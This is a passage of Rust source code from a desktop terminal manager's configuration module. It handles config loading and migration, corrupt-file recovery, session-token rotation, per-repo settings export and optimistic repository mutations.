        set_json_path(&mut doc, path, value.clone())?;
        serde_json::from_value(doc).map_err(|e| format!("Invalid value for `{path}`: {e}"))
    })
}

/// Issue a fresh remote-access session token and persist it.
///
/// Shared by the desktop IPC command and `POST /auth/rotate-session-token`, which each
/// had their own copy. Both copies updated `state.session_token` and the file but never
/// `state.config`, so the in-memory config kept the OLD token — and the next unrelated
/// save wrote that stale token straight back to the vault, silently resurrecting a
/// credential the user had just rotated away. Going through `commit_config_change` keeps
/// the three views (vault, disk, memory) in agreement by construction.
///
/// `state.session_token` is updated only after the write succeeds: a token that could not
/// be persisted must not start authenticating requests it would lose at restart.
pub(crate) fn rotate_session_token(state: &crate::AppState) -> Result<String, String> {
    let new_token = uuid::Uuid::new_v4().to_string();

    commit_config_change(state, |current| {
        let mut next = current.clone();
        next.services.auth.session_token = new_token.clone();
        next.services.auth.session_token_exists = true;
        Ok(next)
    })?;

    *state.session_token.write() = new_token.clone();
    Ok(new_token)
}

/// Store a session token generated at startup, so the next start reuses it.
///
/// `tuic-remote` used to keep its generated token in memory only: every restart
/// changed it and logged out every paired phone. The change goes through a fresh
/// load, not the caller's in-memory config, because that one carries runtime
/// overrides (forced port, forced `lan_auth_bypass = false`) that must not reach
/// the file. Best effort for the caller: a host without a usable vault keeps the
/// old in-memory behaviour.
#[cfg(any(test, not(feature = "desktop")))]
pub(crate) fn persist_session_token(token: &str) -> Result<(), String> {
    let mut stored = load_app_config();
    stored.services.auth.session_token = token.to_string();
    stored.services.auth.session_token_exists = true;
    save_app_config(stored)
}

/// Read and hydrate `config.json` without taking either config lock.
///
/// The caller decides the locking span because both `load_app_config` and the
/// delta commit path must keep the cross-process lock from this read through a
/// possible rewrite. The boolean reports that plaintext credentials were moved
/// to the vault, or a legacy default was migrated, and the document
/// must be persisted before releasing that lock.
fn read_app_config_unlocked(
    path: &std::path::Path,
) -> Result<(AppConfig, bool), AppConfigReadError> {
    read_app_config_unlocked_for_version(path, env!("CARGO_PKG_VERSION"))
}

fn read_app_config_unlocked_for_version(
    path: &std::path::Path,
    version: &str,
) -> Result<(AppConfig, bool), AppConfigReadError> {
    if !path.exists() {
        return Ok((AppConfig::default(), false));
    }
    let content = match std::fs::read_to_string(path) {
        Ok(s) => s,
        Err(e) => {
            tracing::warn!(path = %path.display(), "Could not read config: {e}");
            let message = format!("Could not read {}: {e}", path.display());
            // `InvalidData` (non-UTF-8 bytes) is a property of the file, not a transient
            // I/O failure: it will never read, so it is as corrupt as unparseable JSON.
            return Err(if e.kind() == std::io::ErrorKind::InvalidData {
                AppConfigReadError::Corrupt(message)
            } else {
                AppConfigReadError::Unreadable(message)
            });
        }
    };
    #[cfg(test)]
    test_load_app_config_delay();
    let mut val: serde_json::Value = match serde_json::from_str(&content) {
        Ok(v) => v,
        Err(e) => {
            tracing::error!(path = %path.display(), "Corrupt config: {e}");
            return Err(AppConfigReadError::Corrupt(format!(
                "Corrupt {}: {e}",
                path.display()
            )));
        }
    };
    migrate_flat_services(&mut val);
    drop_removed_ai_chat_mcp_http(&mut val);
    let migrated_capabilities = val.get("disabled_native_tools").is_some();
    // Before the single opt-in, a document without a saved policy denied settings.
    let unsaved_capabilities =
        val.get("mcp_capabilities").is_none() && val.get("disabled_native_tools").is_none();
    let (mut config, fields) = recover_app_config_fields(val).map_err(|e| {
        AppConfigReadError::Corrupt(format!("Invalid config {}: {e}", path.display()))
    })?;
    let migrated_settings_opt_in = migrate_settings_mcp_opt_in(
        &mut config,
        unsaved_capabilities
            || fields
                .iter()
                .any(|field| field.starts_with("mcp_capabilities")),
    );
    config.config_recovery = None;
    let recovered = !fields.is_empty();
    if recovered {
        // Preserve the exact original BEFORE hydration or any migration can rewrite it.
        let aside = preserve_corrupt_config(path).ok_or_else(|| {
            // DEFERRED (2026-10-31) — a failed backup rename returns defaults instead
            // of recovered siblings. Recovery currently assumes rename succeeds;
            // do not rewrite the original when its backup cannot be preserved.
            AppConfigReadError::Unreadable(format!(
                "Could not preserve damaged config {}",
                path.display()
            ))
        })?;
        tracing::warn!(source = "config", fields = ?fields, backup = %aside.display(), "Recovered invalid config fields");
        config.config_recovery = Some(ConfigRecovery {
            fields,
            backup_path: aside.display().to_string(),
        });
    }
    let migrated_secret = hydrate_app_config_secrets(&mut config);
    let migrated_duration = migrate_legacy_session_token_duration(&mut config);
    let migrated_channel = migrate_legacy_beta_channel(&mut config, version);
    let migrated_reflow = migrate_legacy_scrollback_reflow(&mut config);
    Ok((
        config,
        recovered
            || migrated_secret
            || migrated_duration
            || migrated_channel
            || migrated_reflow
            || migrated_capabilities
            || migrated_settings_opt_in,
    ))
}

/// MCP settings access has one visible switch: `settings_mcp_enabled`.
/// A saved `settings` capability denial, or a policy the old default denied
/// (`implied_denial`), turns that switch off. Values are never ORed together,
/// so no legacy combination widens access. Returns whether the config changed.
pub(crate) fn migrate_settings_mcp_opt_in(config: &mut AppConfig, implied_denial: bool) -> bool {
    let saved_denial = config.mcp_capabilities.take_settings_denial();
    let disabled =
        (saved_denial || implied_denial) && std::mem::take(&mut config.settings_mcp_enabled);
    saved_denial || disabled
}

/// Use serde itself as the type oracle, not a second schema that can drift.
/// Valid documents take one parse. Only damaged documents probe saved fields against
/// a valid baseline; objects recurse so a bad service leaf cannot reset its siblings.
fn recover_app_config_fields(
    mut value: serde_json::Value,
) -> Result<(AppConfig, Vec<String>), String> {
    let defaults = serde_json::to_value(AppConfig::default()).map_err(|e| e.to_string())?;
    let object = value
        .as_object_mut()
        .ok_or("config must be a JSON object")?;
    let mut fields = Vec::new();
    for key in ["font_family", "font_size", "theme"] {
        if !object.contains_key(key) {
            object.insert(key.to_string(), defaults[key].clone());
            fields.push(key.to_string());
        }
    }
    if let Ok(config) = serde_json::from_value(value.clone()) {
        return Ok((config, fields));
    }
    // Retain serde's intentional missing-key semantics (notably the legacy
    // migration markers and MCP opt-in), rather than filling the whole document
    // with fresh-install defaults.
    let baseline: AppConfig = serde_json::from_value(serde_json::json!({
        "font_family": defaults["font_family"],
        "font_size": defaults["font_size"],
        "theme": defaults["theme"],
    }))
    .map_err(|e| e.to_string())?;
    let mut repaired = serde_json::to_value(baseline).map_err(|e| e.to_string())?;
    for (key, saved) in value.as_object().ok_or("config must be a JSON object")? {
        let pointer = format!("/{}", key.replace('~', "~0").replace('/', "~1"));
        recover_app_config_field(&mut repaired, &defaults, &pointer, saved, &mut fields);
    }
    let config = serde_json::from_value(repaired).map_err(|e| e.to_string())?;
    fields.sort();
    fields.dedup();
    Ok((config, fields))
}

fn recover_app_config_field(
    repaired: &mut serde_json::Value,
    defaults: &serde_json::Value,
    pointer: &str,
    saved: &serde_json::Value,
    fields: &mut Vec<String>,
) {
    // Serialized defaults omit some known fields (notably empty secrets).
    // Insert before probing so serde, not pointer presence, validates the key.
    // Unknown keys still pass the probe and are ignored by the final typed load.
    let (parent_pointer, key) = pointer.rsplit_once('/').expect("field pointer");
    let key = key.replace("~1", "/").replace("~0", "~");
    let parent = repaired
        .pointer_mut(parent_pointer)
        .and_then(serde_json::Value::as_object_mut)
        .expect("field parent object");
    let previous = parent.insert(key.clone(), saved.clone());
    if serde_json::from_value::<AppConfig>(repaired.clone()).is_ok() {
        return;
    }
    let parent = repaired
        .pointer_mut(parent_pointer)
        .and_then(serde_json::Value::as_object_mut)
        .expect("field parent object");
    if let Some(previous) = previous {
        parent.insert(key, previous);
    } else {
        parent.remove(&key);
    }
    if let (Some(saved), Some(default)) = (
        saved.as_object(),
        defaults
            .pointer(pointer)
            .and_then(|v| v.as_object())
            .filter(|object| !object.is_empty()),
    ) {
        *repaired.pointer_mut(pointer).expect("existing field") =
            serde_json::Value::Object(default.clone());
        for (key, child) in saved {
            let child_pointer = format!("{pointer}/{}", key.replace('~', "~0").replace('/', "~1"));
            recover_app_config_field(repaired, defaults, &child_pointer, child, fields);
        }
    } else {
        if let Some(default) = defaults.pointer(pointer) {
            *repaired.pointer_mut(pointer).expect("existing field") = default.clone();
        }
        fields.push(pointer.trim_start_matches('/').replace('/', "."));
    }
}

/// Apply the approved changed default once, never overriding a later explicit false.
fn migrate_legacy_scrollback_reflow(config: &mut AppConfig) -> bool {
    if config.scrollback_reflow_migrated {
        return false;
    }
    config.scrollback_reflow = true;
    config.scrollback_reflow_migrated = true;
    true
}

/// Enroll old beta installs once; later explicit channel choices remain authoritative.
fn migrate_legacy_beta_channel(config: &mut AppConfig, version: &str) -> bool {
    if config.beta_channel_migrated || default_update_channel_for_version(version) != "beta" {
        return false;
    }
    if config.update_channel == "stable" {
        config.update_channel = "beta".to_string();
    }
    config.beta_channel_migrated = true;
    true
}

/// Migrate legacy files once, persisting completion even for non-legacy durations.
/// Later explicit 24h choices must survive every reader and writer.
fn migrate_legacy_session_token_duration(config: &mut AppConfig) -> bool {
    if config.session_duration_migrated {
        return false;
    }
    if config.services.auth.session_token_duration_secs == LEGACY_SESSION_TOKEN_DURATION_SECS {
        config.services.auth.session_token_duration_secs = default_session_token_duration_secs();
    }
    config.session_duration_migrated = true;
    true
}

/// Why `read_app_config_unlocked` could not produce a config.
///
/// The split is not cosmetic. `Corrupt` means the bytes on disk are not a usable config
/// document, so the caller that falls back to defaults must move the file aside before
/// anything writes over it. `Unreadable` means the document may be perfectly intact and
/// only the I/O failed — moving THAT aside would turn a transient permission error into
/// exactly the data loss the preservation exists to prevent.
enum AppConfigReadError {
    Unreadable(String),
    Corrupt(String),
}

impl From<AppConfigReadError> for String {
    fn from(error: AppConfigReadError) -> Self {
        match error {
            AppConfigReadError::Unreadable(message) | AppConfigReadError::Corrupt(message) => {
                message
            }
        }
    }
}

pub(crate) fn load_app_config() -> AppConfig {
    load_app_config_for_version(env!("CARGO_PKG_VERSION"))
}

fn load_app_config_for_version(version: &str) -> AppConfig {
    // CONFIG_WRITE_LOCK is held across the read AND the conditional migration write
    // below, so a concurrent writer *in this process* can never land between the two.
    // That alone is not enough: a second TUICommander process (e.g. a `make dev` debug
    // build sharing the config dir with the installed release build) is invisible to
    // this mutex. The cross-process file lock must be held for the exact same span —
    // acquired here, before the read, not just at write time — otherwise process A can
    // read, process B can write a newer config, and A's later migration write clobbers
    // B's update with a stale copy.
    let _guard = config_write_lock();
    let file = ConfigFile::<AppConfig>::new(APP_CONFIG_FILE);
    let _file_lock = match file.acquire_file_lock() {
        Ok(lock) => Some(lock),
        Err(e) => {
            // Degrade to the old (in-process-only) protection rather than returning
            // AppConfig::default() and discarding the user's real config over a
            // transient lock failure.
            tracing::warn!(
                "Could not acquire config file lock for load_app_config, proceeding \
                 without cross-process protection: {e}"
            );
            None
        }
    };

    let path = config_dir().join(APP_CONFIG_FILE);
    let (config, migrated) = match read_app_config_unlocked_for_version(&path, version) {
        Ok(loaded) => loaded,
        Err(error) => {
            // Defaults are the only value that can be returned here, and the very next
            // thing done with them is a WRITE: lib.rs's first-run branch sees an empty
            // session token and empty VAPID keys, fills them in and saves the whole
            // document. Unless the unparseable file is moved aside first, that save
            // destroys a config the user could still have repaired by hand.
            //
            // Only for `Corrupt`. An `Unreadable` file may be intact — renaming on a
            // transient I/O error would be the data loss this branch exists to avoid.
            if matches!(error, AppConfigReadError::Corrupt(_)) {
                match preserve_corrupt_config(&path) {
                    Some(aside) => tracing::error!(
                        source = "config",
                        preserved_as = %aside.display(),
                        "Unparseable config.json moved aside; starting from defaults"
                    ),
                    None => tracing::error!(
                        source = "config",
                        path = %path.display(),
                        "Unparseable config.json could NOT be moved aside; the next save will overwrite it"
                    ),
                }
            }
            // Defaults carry `*_exists = false`, so the save that follows would delete
            // every vault secret. Read them back so a failed load never wipes the vault.
            let mut defaults = AppConfig::default();
            let _ = hydrate_app_config_secrets(&mut defaults);
            (defaults, false)
        }
    };
    if migrated {
        // A plaintext secret was moved into the vault, or a legacy default
        // was migrated. Rewrite immediately —
        // config_for_disk strips the cleartext — otherwise it stays readable in
        // config.json until some unrelated setting happens to be saved.
        //
        // save_app_config_with, not save_app_config_locked: we already hold both
        // the in-process AND the file lock in this scope. save_app_config_locked
        // persists via write_holding_lock, which would call acquire_file_lock a
        // second time from this same process and deadlock.
        if let Err(e) =
            save_app_config_with(config.clone(), |disk_config| file.write_atomic(disk_config))
        {
            tracing::warn!(
                source = "config",
                "Applied a config migration but could not rewrite config.json: {e}"
            );
        }
    }
    config
}

/// Acquire both locks and replace the complete AppConfig document.
///
/// This is reserved for bootstrap and explicit replacement paths. Interactive config
/// mutation goes through `commit_config_change`, which applies a delta to the latest
/// locked disk value instead of replacing it with a stale snapshot.
pub(crate) fn save_app_config(config: AppConfig) -> Result<(), String> {
    let _guard = config_write_lock();
    save_app_config_locked(config, &_guard)
}

/// Persist `config`. Precondition: the caller MUST already hold `CONFIG_WRITE_LOCK`
/// — enforced by the `&ConfigWriteGuard` parameter.
fn save_app_config_locked(config: AppConfig, guard: &ConfigWriteGuard) -> Result<(), String> {
    // A failed load hands callers defaults, and boot / persist_session_token / set-password
    // then save the whole document. Never replace a file that exists but cannot be read.
    let path = config_dir().join(APP_CONFIG_FILE);
    if path.exists()
        && let Err(e) = std::fs::File::open(&path)
    {
        tracing::error!(source = "config", path = %path.display(), "Refusing to overwrite unreadable config: {e}");
        return Err(format!(
            "Refusing to overwrite unreadable {}: {e}",
            path.display()
        ));
    }
    save_app_config_with(config, |disk_config| {
        ConfigFile::<AppConfig>::new(APP_CONFIG_FILE).write_holding_lock(guard, disk_config)
    })
}

fn save_app_config_with<F>(config: AppConfig, persist_disk: F) -> Result<(), String>
where
    F: FnOnce(&AppConfig) -> Result<(), String>,
{
    let snapshot = AppSecretSnapshot::capture()?;
    let result = config_for_disk(config).and_then(|disk_config| persist_disk(&disk_config));
    if let Err(primary) = result {
        return match snapshot.restore() {
            Ok(()) => Err(primary),
            Err(rollback) => Err(format!(
                "{primary}; credential rollback also failed: {rollback}"
            )),
        };
    }
    Ok(())
}

// Notification config
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_notification_config() -> NotificationConfig {
    load_notification_config_in(&config_dir())
}

/// Read the notification owner document in this AppState's config directory.
pub(crate) fn load_notification_config_in(dir: &std::path::Path) -> NotificationConfig {
    load_json_config_from_path(&dir.join(NOTIFICATION_CONFIG_FILE))
}

pub(crate) fn save_notification_config(
    base: NotificationConfig,
    config: NotificationConfig,
) -> Result<(), String> {
    let file: ConfigFile<NotificationConfig> = ConfigFile::new(NOTIFICATION_CONFIG_FILE);
    file.save_delta(&base, &config)
}

// UI prefs
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_ui_prefs() -> UIPrefsConfig {
    load_json_config(UI_PREFS_FILE)
}

/// Returns whether the file on disk changed; an identical save is a no-op.
pub(crate) fn save_ui_prefs(base: UIPrefsConfig, config: UIPrefsConfig) -> Result<bool, String> {
    let file: ConfigFile<UIPrefsConfig> = ConfigFile::new(UI_PREFS_FILE);
    file.save_delta_changed(&base, &config)
}

// Repo settings
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_repo_settings() -> RepoSettingsMap {
    load_json_config(REPO_SETTINGS_FILE)
}

pub(crate) fn save_repo_settings(
    base: RepoSettingsMap,
    config: RepoSettingsMap,
) -> Result<(), String> {
    let file: ConfigFile<RepoSettingsMap> = ConfigFile::new(REPO_SETTINGS_FILE);
    file.save_delta(&base, &config)
}

/// Set or clear a human-readable label for a branch/worktree within a repo.
/// `label = None` removes the label. Idempotent; no-ops on unknown repo paths.
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn set_branch_label(
    repo_path: String,
    branch_name: String,
    label: Option<String>,
) -> Result<(), String> {
    let file: ConfigFile<RepoSettingsMap> = ConfigFile::new(REPO_SETTINGS_FILE);
    file.update(|settings| {
        let Some(entry) = settings.repos.get_mut(&repo_path) else {
            return false;
        };
        match &label {
            Some(l) if !l.trim().is_empty() => {
                entry
                    .branch_labels
                    .insert(branch_name.clone(), l.trim().to_string());
            }
            _ => {
                entry.branch_labels.remove(&branch_name);
            }
        }
        true
    })
}

/// Follow a branch rename: move the label from `old_name` to `new_name`.
/// No-op when the repo or the label is unknown; an existing label on `new_name`
/// is replaced, because the renamed branch is the one the user labelled.
pub(crate) fn move_branch_label(
    repo_path: &str,
    old_name: &str,
    new_name: &str,
) -> Result<(), String> {
    let file: ConfigFile<RepoSettingsMap> = ConfigFile::new(REPO_SETTINGS_FILE);
    file.update(|settings| {
        let Some(entry) = settings.repos.get_mut(repo_path) else {
            return false;
        };
        let Some(label) = entry.branch_labels.remove(old_name) else {
            return false;
        };
        entry.branch_labels.insert(new_name.to_string(), label);
        true
    })
}

/// Remove a branch label — called by worktree deletion to keep config tidy.
pub(crate) fn remove_branch_label(repo_path: &str, branch_name: &str) {
    let file: ConfigFile<RepoSettingsMap> = ConfigFile::new(REPO_SETTINGS_FILE);
    let result = file.update(|settings| {
        settings
            .repos
            .get_mut(repo_path)
            .is_some_and(|entry| entry.branch_labels.remove(branch_name).is_some())
    });
    if let Err(e) = result {
        tracing::warn!("Failed to save config after removing branch label: {e}");
    }
}

#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn check_has_custom_settings(path: String) -> bool {
    let settings: RepoSettingsMap = load_json_config(REPO_SETTINGS_FILE);
    settings
        .repos
        .get(&path)
        .is_some_and(|entry| entry.has_custom_settings())
}

// Repo local config (.tuic.json in repo root)
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_repo_local_config(repo_path: String) -> Option<RepoLocalConfig> {
    load_repo_local_config_from_path(std::path::Path::new(&repo_path))
}

/// Overlay a repo's per-repo overrides onto an existing `.tuic.json` config.
/// Only fields the user explicitly set per-repo (`Some`) are copied; `None`
/// (inherit-from-global) leaves any existing value in `base` untouched, so the
/// committed file stays a sparse, intentional set of choices. Script fields are
/// never copied — `RepoLocalConfig` has none (repo-committed scripts are unsafe
/// to run without a trust prompt).
/// Fill the team-shareable worktree/branch fields of a `RepoLocalConfig` with
/// the global defaults wherever the config doesn't already specify them.
///
/// Used when exporting `.tuic.json` so teammates inherit the user's *effective*
/// settings, not just the (usually empty) set of per-repo overrides. Fields the
/// config already specifies (e.g. a manually-set `.tuic.json` value) are left
/// untouched, and `mcp_upstreams` is never populated from defaults (it has none).
fn fill_repo_local_defaults(
    mut base: RepoLocalConfig,
    defaults: &RepoDefaultsConfig,
) -> RepoLocalConfig {
    if base.base_branch.is_none() {
        base.base_branch = Some(defaults.base_branch.clone());
    }
    if base.copy_ignored_files.is_none() {
        base.copy_ignored_files = Some(defaults.copy_ignored_files);
    }
    if base.copy_untracked_files.is_none() {
        base.copy_untracked_files = Some(defaults.copy_untracked_files);
    }
    if base.worktree_storage.is_none() {
        base.worktree_storage = Some(defaults.worktree_storage.clone());
    }
    if base.delete_branch_on_remove.is_none() {
        base.delete_branch_on_remove = Some(defaults.delete_branch_on_remove);
    }
    if base.archive_retention_days.is_none() {
        base.archive_retention_days = Some(defaults.archive_retention_days);
    }
    if base.auto_archive_merged.is_none() {
        base.auto_archive_merged = Some(defaults.auto_archive_merged);
    }
    if base.orphan_cleanup.is_none() {
        base.orphan_cleanup = Some(defaults.orphan_cleanup.clone());
    }
    if base.pr_merge_strategy.is_none() {
        base.pr_merge_strategy = Some(defaults.pr_merge_strategy.clone());
    }
    if base.after_merge.is_none() {
        base.after_merge = Some(defaults.after_merge.clone());
    }
    if base.auto_delete_on_pr_close.is_none() {
        base.auto_delete_on_pr_close = Some(defaults.auto_delete_on_pr_close.clone());
    }
    base
}

fn overlay_repo_local_config(
    mut base: RepoLocalConfig,
    entry: &RepoSettingsEntry,
) -> RepoLocalConfig {
    if entry.base_branch.is_some() {
        base.base_branch = entry.base_branch.clone();
    }
    if entry.copy_ignored_files.is_some() {
        base.copy_ignored_files = entry.copy_ignored_files;
    }
    if entry.copy_untracked_files.is_some() {
        base.copy_untracked_files = entry.copy_untracked_files;
    }
    if entry.worktree_storage.is_some() {
        base.worktree_storage = entry.worktree_storage.clone();
    }
    if entry.delete_branch_on_remove.is_some() {
        base.delete_branch_on_remove = entry.delete_branch_on_remove;
    }
    if entry.archive_retention_days.is_some() {
        base.archive_retention_days = entry.archive_retention_days;
    }
    if entry.auto_archive_merged.is_some() {
        base.auto_archive_merged = entry.auto_archive_merged;
    }
    if entry.orphan_cleanup.is_some() {
        base.orphan_cleanup = entry.orphan_cleanup.clone();
    }
    if entry.pr_merge_strategy.is_some() {
        base.pr_merge_strategy = entry.pr_merge_strategy.clone();
    }
    if entry.after_merge.is_some() {
        base.after_merge = entry.after_merge.clone();
    }
    if entry.auto_delete_on_pr_close.is_some() {
        base.auto_delete_on_pr_close = entry.auto_delete_on_pr_close.clone();
    }
    if entry.mcp_upstreams.is_some() {
        base.mcp_upstreams = entry.mcp_upstreams.clone();
    }
    base
}

/// The `.tuic.json` of a repository, locked from the app config dir so no lock file appears in the
/// user's repository. Export and the settings adapter share this lock through the same key.
pub(crate) fn repo_local_file<T>(
    config_dir: &std::path::Path,
    root: &std::path::Path,
) -> ConfigFile<T>
where
    T: Serialize + DeserializeOwned + Default,
{
    use sha2::{Digest, Sha256};
    let canonical =
        tuic_ipc::paths::canonicalize_verbatim(root).unwrap_or_else(|_| root.to_path_buf());
    let key = hex::encode(Sha256::digest(canonical.to_string_lossy().as_bytes()));
    ConfigFile::at_path_locked_at(
        root.join(REPO_LOCAL_CONFIG_FILE),
        config_dir
            .join("repo-local-locks")
            .join(format!("{key}.lock")),
    )
}

/// Write the repo's per-repo UI settings into `.tuic.json` at its root so they
/// can be committed and shared with the team. Preserves any existing `.tuic.json`
/// values for fields left as inherit-from-global.
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn save_repo_local_config(repo_path: String) -> Result<(), String> {
    let dir = std::path::Path::new(&repo_path);
    let entry = load_repo_settings().repos.remove(&repo_path);
    let defaults = load_repo_defaults();
    // Share the local settings adapter's lock so export cannot overwrite a concurrent patch.
    let file = repo_local_file::<RepoLocalConfig>(&config_dir(), dir);
    file.update_preserving_invalid(|config| {
        let base = fill_repo_local_defaults(config.clone(), &defaults);
        *config = match entry.as_ref() {
            Some(entry) => overlay_repo_local_config(base, entry),
            None => base,
        };
        Ok(((), true))
    })?;
    Ok(())
}

// Repo defaults (global defaults for all repos)
#[cfg_attr(feature = "desktop", tauri::command)]
pub(crate) fn load_repo_defaults() -> RepoDefaultsConfig {
    load_json_config(REPO_DEFAULTS_FILE)
}

pub(crate) fn save_repo_defaults(
    base: RepoDefaultsConfig,
    config: RepoDefaultsConfig,
) -> Result<(), String> {
    let file: ConfigFile<RepoDefaultsConfig> = ConfigFile::new(REPO_DEFAULTS_FILE);
    file.save_delta(&base, &config)
}

/// Resolve the effective setup script for a repo using the three-tier hierarchy:
/// per-repo override > global defaults. Returns `None` if the resolved script is empty.
pub(crate) fn resolve_effective_setup_script(repo_path: &str) -> Option<String> {
    let settings: RepoSettingsMap = load_json_config(REPO_SETTINGS_FILE);
    let defaults: RepoDefaultsConfig = load_json_config(REPO_DEFAULTS_FILE);
    resolve_setup_script_from(&settings, &defaults, repo_path)
}

fn resolve_setup_script_from(
    settings: &RepoSettingsMap,
    defaults: &RepoDefaultsConfig,
    repo_path: &str,
) -> Option<String> {
    if let Some(Some(script)) = settings.repos.get(repo_path).map(|e| &e.setup_script) {
        return if script.is_empty() {
            None
        } else {
            Some(script.clone())
        };
    }
    if !defaults.setup_script.is_empty() {
        return Some(defaults.setup_script.clone());
    }
    None
}

// Repositories (frontend JSON shape with backend-owned saved role metadata)

const REPOSITORY_MUTATION_VERSION: u8 = 1;

/// One optimistic mutation of an ID-keyed JSON record. `None` means the record
/// did not exist (`before`) or must be removed (`after`). The expectation is
/// checked while holding the cross-process file lock, so a stale client can
/// never overwrite a concurrent edit to the same repository/group silently.
#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
struct KeyedRepositoryMutation {
    id: String,
    before: Option<serde_json::Value>,
    after: Option<serde_json::Value>,
}

#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
struct RepositoryFieldMutation {
    before: serde_json::Value,
    after: serde_json::Value,
}

/// Delta protocol carried inside the existing `save_repositories(config)`
/// argument and `PUT /config/repositories` body. Keeping the existing command
/// and route means desktop IPC and browser HTTP use the exact same contract.
#[derive(Debug, Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
struct RepositoryMutationBatch {
    mutation_version: u8,
    #[serde(default)]
    repos: Vec<KeyedRepositoryMutation>,
    #[serde(default)]
    groups: Vec<KeyedRepositoryMutation>,
    #[serde(default)]
    repo_order: Option<RepositoryFieldMutation>,
    #[serde(default)]
    active_repo_path: Option<RepositoryFieldMutation>,
    #[serde(default)]
    group_order: Option<RepositoryFieldMutation>,
}

#[derive(Debug)]
pub(crate) enum RepositorySaveError {
    Conflict(String),
    Invalid(String),
    Io(String),
}

impl std::fmt::Display for RepositorySaveError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Conflict(message) => write!(f, "repository configuration conflict: {message}"),
            Self::Invalid(message) => write!(f, "invalid repository mutation: {message}"),
            Self::Io(message) => write!(f, "{message}"),
        }
    }
}

fn json_option_eq(
    current: Option<&serde_json::Value>,
    expected: &Option<serde_json::Value>,
) -> bool {
    match (current, expected) {
        (None, None) => true,
        (Some(current), Some(expected)) => current == expected,
        _ => false,
    }
}

fn validate_keyed_value(
    collection: &str,
    id: &str,
    value: &Option<serde_json::Value>,
) -> Result<(), RepositorySaveError> {
    let Some(value) = value else {
        return Ok(());
    };
    let object = value.as_object().ok_or_else(|| {
        RepositorySaveError::Invalid(format!("{collection} record '{id}' must be an object"))
    })?;
    let identity_field = if collection == "repos" { "path" } else { "id" };
    if let Some(identity) = object.get(identity_field).and_then(|value| value.as_str())
        && identity != id
    {
        return Err(RepositorySaveError::Invalid(format!(
            "{collection} record '{id}' carries mismatched {identity_field} '{identity}'"
        )));
    }
    Ok(())
}

/// Branch fields a window caches rather than intends: every client recomputes
/// them from the repository itself, on its own refresh cadence.
///
/// They must not take part in the compare-and-swap. A repo under active work
/// changes its diffstat every few seconds, so two windows legitimately hold two
/// different values at the same instant, and asserting equality on them turns
/// every save into a conflict. Measured 2026-08-31: `ego` went 331 -> 357
/// additions in 70 seconds while 29 consecutive saves were rejected, wedging
/// unrelated intent — registering a repository — behind a number nobody edited.
const DERIVED_BRANCH_FIELDS: [&str; 8] = [
    "additions",
    "deletions",
    "isMerged",
    "lastActiveTerminal",
    "lastCommitTs",
    "lifecycleStatus",
    "cleanup",
    "cleanupKept",
];

/// Both keys a repository record can hold its entries under.
///
/// `workspaces` is what every client writes once the identity migration has run;
/// `branches` is what a document written before workspaces existed still holds,
/// and it survives on disk until that repo's first save. Both are stripped, so
/// the comparison behaves identically on either side of the migration — a
/// document is only ever under one of them, so this is one path, not two.
const REPOSITORY_ENTRY_KEYS: [&str; 2] = ["workspaces", "branches"];

/// Saved role metadata belongs to the tab, not a second role registry on disk.
pub(crate) fn visit_saved_terminals(
    record: &mut serde_json::Value,
    mut visit: impl FnMut(&mut serde_json::Value),
) {
    for key in REPOSITORY_ENTRY_KEYS {
        let Some(entries) = record
            .get_mut(key)
            .and_then(serde_json::Value::as_object_mut)
        else {
            continue;
        };
        for entry in entries.values_mut() {
            if let Some(tabs) = entry
                .get_mut("savedTerminals")
                .and_then(serde_json::Value::as_array_mut)
            {
                for tab in tabs {
                    visit(tab);
                }
            }
        }
    }
}

fn saved_orchestrator_role(
    state: &crate::state::AppState,
    identity: &str,
) -> Option<serde_json::Value> {
    state
        .orchestrator_peers
        .contains(identity)
        .then(|| state.peer_agents.get(identity))
        .flatten()
        .map(|peer| serde_json::json!({"name":peer.name,"project":peer.project}))
}

/// Registration holds the saved coordinator role lock through the role change and this
/// write. Snapshot saves take the same lock, so an older snapshot cannot undo
/// a new declaration. Update existing tabs even when the frontend has no delta.
pub(crate) fn persist_saved_orchestrator(
    state: &crate::state::AppState,
    identity: &str,
) -> Result<(), String> {
    let role = saved_orchestrator_role(state, identity);
    let changed = ConfigFile::<serde_json::Value>::at_path(repository_file()).update_with_strict(
        |document| {
            let mut changed = false;
            if let Some(repos) = document
                .get_mut("repos")
                .and_then(serde_json::Value::as_object_mut)
            {
                for record in repos.values_mut() {
                    visit_saved_terminals(record, |tab| {
                        if tab.get("tuicSession").and_then(serde_json::Value::as_str)
                            != Some(identity)
                        {
                            return;
                        }
                        if tab.get("orchestrator") == role.as_ref() {
                            return;
                        }
                        if let Some(tab) = tab.as_object_mut() {
                            tab.remove("orchestrator");
                            if let Some(role) = &role {
                                tab.insert("orchestrator".into(), role.clone());
                            }
                            changed = true;
                        }
                    });
                }
            }
            Ok((changed, changed))
        },
    )?;
    if changed {
        state.notify_repositories_changed();
    }
    Ok(())
}

/// The role was declared through register before the tab snapshot was saved.
/// Restore its mailbox and managed parent links before transports start; a
/// reconnect binds the new protocol session without declaring the role again.
pub(crate) fn restore_saved_orchestrators(state: &crate::state::AppState) {
    let mut repositories = load_repositories();
    let retained = crate::suspended_sessions::list().unwrap_or_else(|error| {
        tracing::warn!(%error, "Cannot restore suspended tab task metadata");
        Default::default()
    });
    let Some(repos) = repositories
        .get_mut("repos")
        .and_then(serde_json::Value::as_object_mut)
    else {
        return;
    };
    for record in repos.values_mut() {
        visit_saved_terminals(record, |tab| {
            if tab.get("agentType").is_none_or(serde_json::Value::is_null)
                && tab.get("suspended").and_then(serde_json::Value::as_bool) != Some(true)
            {
                return;
            }
            let Some(identity) = tab.get("tuicSession").and_then(serde_json::Value::as_str) else {
                return;
            };
            let managed = retained
                .get(identity)
                .map(|record| record.managed.clone())
                .or_else(|| {
                    tab.get("managedSessionState").cloned().and_then(|value| {
